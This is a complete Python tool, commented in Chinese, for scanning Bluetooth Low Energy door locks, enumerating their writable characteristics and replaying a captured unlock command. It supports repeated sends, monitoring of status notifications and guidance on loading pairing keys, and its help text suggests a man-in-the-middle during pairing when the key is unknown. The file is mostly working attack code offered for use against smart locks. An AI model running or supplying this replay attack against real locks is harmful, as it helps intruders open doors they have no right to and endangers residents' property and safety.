#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ble_replay.py —— BLE 门锁扫描 / 枚举 / 重放 / 通知监听

场景：已通过 HCI 日志或 nRF Sniffer 抓到最后一次开锁的 ATT 写操作，
      拿到 handle 与 payload，需要稳定地重发（支持重复、延时、有/无应答）。

用法:
    # 扫描周围 BLE 设备
    python ble_replay.py --scan --timeout 8

    # 枚举目标设备的服务/特征值（拿 handle 和 properties）
    python ble_replay.py --addr AA:BB:CC:DD:EE:FF --enumerate

    # 按 handle 重放（0x0012 是 handle，01 是载荷）
    python ble_replay.py --addr AA:BB:CC:DD:EE:FF --replay 0x0012:01

    # 按 UUID 重放（不依赖 handle，跨设备更稳）
    python ble_replay.py --addr AA:BB:CC:DD:EE:FF \
        --replay-uuid 0000fff1-0000-1000-8000-00805f9b34fb:a55a0100

    # 重复 3 次，间隔 2 秒（测试计数器/nonce 行为）
    python ble_replay.py --addr AA:BB:CC:DD:EE:FF --replay 0x0012:01 --repeat 3 --interval 2

    # 监听通知（开锁后锁的状态回传）
    python ble_replay.py --addr AA:BB:CC:DD:EE:FF --notify 0x0014 --duration 20

    # 枚举 + 把结果存成 json，供后续对照
    python ble_replay.py --addr AA:BB:CC:DD:EE:FF --enumerate --json out.json

依赖: pip install bleak
"""

import argparse
import asyncio
import json
import sys
from datetime import datetime

try:
    from bleak import BleakClient, BleakScanner
    HAS_BLEAK = True
except ImportError:                      # 允许 --help 在未安装依赖时也能看
    BleakClient = BleakScanner = None
    HAS_BLEAK = False


def ts():
    return datetime.now().strftime("%H:%M:%S.%f")[:-3]


def norm_uuid(u):
    """把 16 位短 UUID 展开成 128 位，便于比较"""
    u = str(u).lower()
    if len(u) == 4:
        return f"0000{u}-0000-1000-8000-00805f9b34fb"
    return u


def parse_kv(s):
    """'0x0012:01' 或 'uuid:a55a0100' → (key, bytes)"""
    if ":" not in s:
        sys.exit(f"[-] 格式应为 <handle|uuid>:<hex>，收到: {s}")
    k, v = s.split(":", 1)
    v = v.replace(" ", "").replace("0x", "")
    if len(v) % 2:
        sys.exit(f"[-] 载荷 hex 长度必须为偶数: {v}")
    try:
        payload = bytes.fromhex(v)
    except ValueError:
        sys.exit(f"[-] 载荷不是合法 hex: {v}")
    if len(payload) > 512:
        sys.exit("[-] 载荷过长（>512B），BLE ATT 单包上限 512")
    return k.strip(), payload


async def do_scan(timeout):
    print(f"[*] 扫描 {timeout}s ...")
    devices = await BleakScanner.discover(timeout=timeout, return_adv=True)
    rows = []
    for addr, (dev, adv) in devices.items():
        rows.append({
            "address": dev.address,
            "name": dev.name or "",
            "rssi": adv.rssi,
            "service_uuids": [norm_uuid(u) for u in (adv.service_uuids or [])],
            "manufacturer_data": {k: v.hex() for k, v in (adv.manufacturer_data or {}).items()},
        })
    rows.sort(key=lambda r: -(r["rssi"] or -999))
    print(f"\n{'ADDRESS':<20} {'RSSI':>5}  {'NAME':<24} SERVICES")
    print("-" * 100)
    for r in rows:
        svc = ",".join(s[:8] for s in r["service_uuids"][:2]) or "-"
        print(f"{r['address']:<20} {r['rssi']:>5}  {r['name'][:24]:<24} {svc}")
    print(f"\n[*] 共 {len(rows)} 台。挑出目标后：--addr <ADDRESS> --enumerate")
    return rows


def build_index(client):
    """建立 handle→char 与 uuid→char 两张表"""
    by_handle, by_uuid = {}, {}
    for service in client.services:
        for ch in service.characteristics:
            h = getattr(ch, "handle", None)
            entry = {
                "handle": h,
                "uuid": norm_uuid(ch.uuid),
                "description": getattr(ch, "description", "") or "",
                "properties": list(ch.properties),
                "service": norm_uuid(service.uuid),
            }
            if h is not None:
                by_handle[h] = ch
                by_handle[f"0x{h:04x}"] = ch
            by_uuid[entry["uuid"]] = ch
            # 16 位短形式也登记一份
            if len(ch.uuid) == 4:
                by_uuid[norm_uuid("0x" + ch.uuid[2:] if ch.uuid.startswith("0x") else ch.uuid)] = ch
    return by_handle, by_uuid


async def do_enumerate(addr, json_out):
    print(f"[*] 连接 {addr} ...")
    async with BleakClient(addr, timeout=20.0) as client:
        print(f"[+] 已连接: {client.address}  mtu={getattr(client, 'mtu_size', '?')}")
        out = {"address": client.address, "services": []}
        print(f"\n{'SERVICE':<40} {'CHAR HANDLE':<12} {'UUID':<40} PROPERTIES")
        print("-" * 120)
        for service in client.services:
            svc_uuid = norm_uuid(service.uuid)
            svc_entry = {"uuid": svc_uuid,
                         "description": getattr(service, "description", "") or "",
                         "characteristics": []}
            print(f"\n[{svc_uuid}] {getattr(service, 'description', '') or ''}")
            for ch in service.characteristics:
                h = getattr(ch, "handle", None)
                hs = f"0x{h:04x}" if h is not None else "-"
                props = ",".join(ch.properties)
                print(f"  {svc_uuid:<38} {hs:<12} {norm_uuid(ch.uuid):<40} {props}")
                svc_entry["characteristics"].append({
                    "handle": h, "handle_hex": hs, "uuid": norm_uuid(ch.uuid),
                    "properties": list(ch.properties),
                    "description": getattr(ch, "description", "") or "",
                })
            out["services"].append(svc_entry)
        if json_out:
            with open(json_out, "w", encoding="utf-8") as f:
                json.dump(out, f, ensure_ascii=False, indent=2)
            print(f"\n[+] 枚举结果: {json_out}")
        # 提示可直接重放的特征值
        writable = [c for s in out["services"] for c in s["characteristics"]
                    if any(p.startswith("write") for p in c["properties"])]
        if writable:
            print("\n[*] 可写特征值（重放候选，优先试 write-without-response）:")
            for c in writable:
                print(f"    {c['handle_hex']:<8} {c['uuid']}  ({','.join(c['properties'])})")
        return out


async def do_replay(addr, key, payload, with_response, repeat, interval, verbose):
    async with BleakClient(addr, timeout=20.0) as client:
        if not client.is_connected:
            sys.exit("[-] 连接失败")
        if verbose:
            print(f"[+] 已连接 {addr}")
        by_handle, by_uuid = build_index(client)

        target = None
        k = key.strip()
        if k.lower().startswith("0x"):
            target = by_handle.get(int(k, 16))
        elif len(k) <= 4:
            target = by_handle.get(int(k, 16)) if all(c in "0123456789abcdefABCDEF" for c in k) else None
        if target is None:
            target = by_uuid.get(norm_uuid(k))
        if target is None:
            sys.exit(f"[-] 找不到特征值 {key}。先跑 --enumerate 确认 handle/uuid")

        props = list(target.properties)
        if verbose:
            print(f"[*] 目标: {getattr(target,'handle',None)} {norm_uuid(target.uuid)}  {props}")
            print(f"[*] 载荷: {payload.hex()}  ({len(payload)}B)  response={with_response}")

        if not any(p.startswith("write") for p in props) and "write" not in "".join(props):
            print(f"[!] 该特征值不可写（{props}），但仍尝试发送")
        if "write-without-response" in props and with_response:
            print("[!] 该特征仅支持无应答写，改用 response=False")
            with_response = False

        ok = 0
        for i in range(1, repeat + 1):
            try:
                await client.write_gatt_char(target, payload, response=with_response)
                ok += 1
                mode = "req" if with_response else "cmd"
                print(f"[{ts()}] [{i}/{repeat}] 发送 {mode} {payload.hex()} → OK")
            except Exception as e:  # noqa: BLE001
                print(f"[{ts()}] [{i}/{repeat}] 发送失败: {type(e).__name__}: {e}")
            if i < repeat:
                await asyncio.sleep(interval)
        print(f"\n[+] 成功 {ok}/{repeat}")
        return ok


async def do_notify(addr, key, duration):
    by_handle, by_uuid = {}, {}
    got = []

    def cb(sender, data: bytearray):
        h = getattr(sender, "handle", None)
        hs = f"0x{h:04x}" if h is not None else "?"
        got.append({"time": ts(), "handle": hs, "hex": data.hex()})
        print(f"[{ts()}] NOTIFY {hs}  {data.hex()}  |{''.join(chr(b) if 32 <= b < 127 else '.' for b in data)}|")

    async with BleakClient(addr, timeout=20.0) as client:
        by_handle, by_uuid = build_index(client)
        target = None
        k = key.strip()
        if k.lower().startswith("0x"):
            target = by_handle.get(int(k, 16))
        if target is None:
            target = by_uuid.get(norm_uuid(k))
        if target is None:
            sys.exit(f"[-] 找不到特征值 {key}")

        await client.start_notify(target, cb)
        print(f"[*] 监听 {getattr(target,'handle',None)} {norm_uuid(target.uuid)} {duration}s ...")
        await asyncio.sleep(duration)
        try:
            await client.stop_notify(target)
        except Exception:  # noqa: BLE001
            pass
        print(f"\n[+] 收到 {len(got)} 条通知")
        for g in got:
            print(f"    {g['time']}  {g['handle']}  {g['hex']}")
        return got


def main():
    ap = argparse.ArgumentParser(description="BLE 门锁扫描/枚举/重放")
    ap.add_argument("--scan", action="store_true", help="扫描周围设备")
    ap.add_argument("--timeout", type=float, default=8.0, help="扫描时长")
    ap.add_argument("--addr", help="目标 MAC/地址")
    ap.add_argument("--enumerate", action="store_true", help="枚举服务与特征值")
    ap.add_argument("--replay", help="<handle>:<hex>，如 0x0012:01")
    ap.add_argument("--replay-uuid", help="<uuid>:<hex>")
    ap.add_argument("--notify", help="监听指定特征值通知，如 0x0014")
    ap.add_argument("--duration", type=float, default=15.0, help="监听时长")
    ap.add_argument("--with-response", action="store_true", help="用 Write Request（有应答）")
    ap.add_argument("--repeat", type=int, default=1, help="重复次数")
    ap.add_argument("--interval", type=float, default=2.0, help="重复间隔秒")
    ap.add_argument("--json", help="枚举结果输出文件")
    ap.add_argument("--ltk", help="提示：需要加密链路时如何注入 LTK")
    ap.add_argument("-q", "--quiet", action="store_true")
    args = ap.parse_args()

    if not HAS_BLEAK:
        sys.exit("需要 bleak: pip install bleak")

    if args.ltk:
        print("""加密链路（LESC）说明：

  Windows: WinRT 不开放 LTK 注入，必须先用「设置 → 蓝牙和其他设备」正常配对一次，
           配对后系统会缓存 LTK，之后 bleak 连接即为加密链路。
  Linux  : 用 btmgmt 或 bluetoothctl 注入：
             sudo bluetoothctl
             > pair AA:BB:CC:DD:EE:FF
             > trust AA:BB:CC:DD:EE:FF
           或直接：
             sudo btmgmt --index 0 load-long-term-keys <addr_type> <addr> <ltk_type> <ltk_hex> <ediv> <rand>
  macOS  : 系统级配对后自动使用缓存密钥。

  若 LTK 未知：转配对瞬间 MITM，或寻找未加密的开锁特征值。""")
        return

    if args.scan:
        asyncio.run(do_scan(args.timeout))
        return

    if not args.addr:
        ap.print_help()
        sys.exit("\n[-] 需要 --addr，或先用 --scan 找设备")

    if args.enumerate:
        asyncio.run(do_enumerate(args.addr, args.json))
        return

    if args.replay or args.replay_uuid:
        spec = args.replay or args.replay_uuid
        key, payload = parse_kv(spec)
        asyncio.run(do_replay(args.addr, key, payload, args.with_response,
                              args.repeat, args.interval, not args.quiet))
        return

    if args.notify:
        asyncio.run(do_notify(args.addr, args.notify, args.duration))
        return

    ap.print_help()


if __name__ == "__main__":
    main()
